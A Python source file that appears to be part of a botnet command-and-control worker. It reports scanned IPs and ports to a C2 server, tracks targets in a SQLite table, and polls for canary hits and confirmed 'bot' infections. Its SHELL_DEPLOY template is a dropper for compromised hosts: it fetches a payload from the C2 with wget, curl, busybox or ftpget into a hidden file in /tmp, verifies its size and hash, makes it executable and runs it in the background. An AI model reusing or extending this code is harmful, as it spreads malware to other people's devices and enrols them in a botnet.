import os, json, sqlite3, time, secrets, random, asyncio, urllib.request, urllib.error

C2   = os.getenv("C2",  "http://127.0.0.1:5000")
PUB  = os.getenv("PUB", "http://127.0.0.1:5000")
API  = os.getenv("API_TOKEN", "admin-token-changeme")
DB   = os.getenv("DB", os.path.join(os.path.dirname(__file__), "..", "c2", "v4.db"))
OWNER= os.getenv("OWNER", f"w{os.getpid()}")

def conn():
    c = sqlite3.connect(DB, timeout=10)
    c.execute("PRAGMA busy_timeout=5000")
    c.row_factory = sqlite3.Row
    return c

def http(path, body=None, timeout=8, method=None):
    url = C2 + path
    data = None if body is None else json.dumps(body).encode()
    r = urllib.request.Request(url, data=data, method=method or ("POST" if data else "GET"))
    r.add_header("x-token", API)
    if data:
        r.add_header("content-type", "application/json")
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return json.loads(resp.read() or b"{}")
    except Exception:
        return {}

async def ahttp(path, body=None, timeout=8):
    return await asyncio.get_event_loop().run_in_executor(None, http, path, body, timeout)

async def ingest(ip, port, kind, trust, banner, fp, source="inet"):
    return await ahttp("/api/ingest", {"ip": ip, "port": port, "kind": kind,
                                       "trust": trust, "banner": banner,
                                       "fp": fp, "source": source})

async def verdict(ip, port, v, delay=0, att=0):
    await ahttp("/api/verdict", {"ip": ip, "port": port, "verdict": v,
                                 "delay": delay, "att": att})

async def status():
    return await ahttp("/api/stats")

def token_of(ip, port):
    with conn() as c:
        r = c.execute("SELECT token FROM tried WHERE ip=? AND port=?", (ip, port)).fetchone()
        return r["token"] if r else ""

async def wait_canary(ca, secs):
    t0 = time.time()
    while time.time() - t0 < secs:
        with conn() as c:
            r = c.execute("SELECT canary_ts FROM tried WHERE canary=?", (ca,)).fetchone()
            if r and r["canary_ts"]:
                return True
        await asyncio.sleep(0.35)
    return False

async def wait_bot(token, secs):
    t0 = time.time()
    while time.time() - t0 < secs:
        with conn() as c:
            r = c.execute("SELECT verdict,arch FROM tried WHERE token=?", (token,)).fetchone()
            if r and r["verdict"] == "bot":
                return r["arch"] or "-"
        await asyncio.sleep(0.4)
    return None

SHELL_DEPLOY = r"""
cd /tmp || exit 1
U='{u}'; A='{a}'; T='{t}'; SZ='{sz}'; SH='{sh}'
rm -f .v4p .v4b
for f in wget curl busybox ftpget; do
  case $f in
    wget) wget -q -O .v4p "$U/p/$A" 2>/dev/null && break;;
    curl) curl -s -m 25 -o .v4p "$U/p/$A" 2>/dev/null && break;;
    busybox) busybox wget -q -O .v4p "$U/p/$A" 2>/dev/null && break;;
    ftpget) ftpget -u a -p a "$U/p/$A" .v4p 2>/dev/null && break;;
  esac
done
[ -s .v4p ] || exit 10
[ "$(wc -c < .v4p | tr -d ' ')" = "$SZ" ] || exit 11
if [ -n "$SH" ] && command -v sha256sum >/dev/null 2>&1; then
  echo "$SH  .v4p" | sha256sum -c - >/dev/null 2>&1 || exit 12
fi
mv .v4p .v4b && chmod 755 .v4b && ./.v4b "$T" >/dev/null 2>&1 &
exit 0
"""
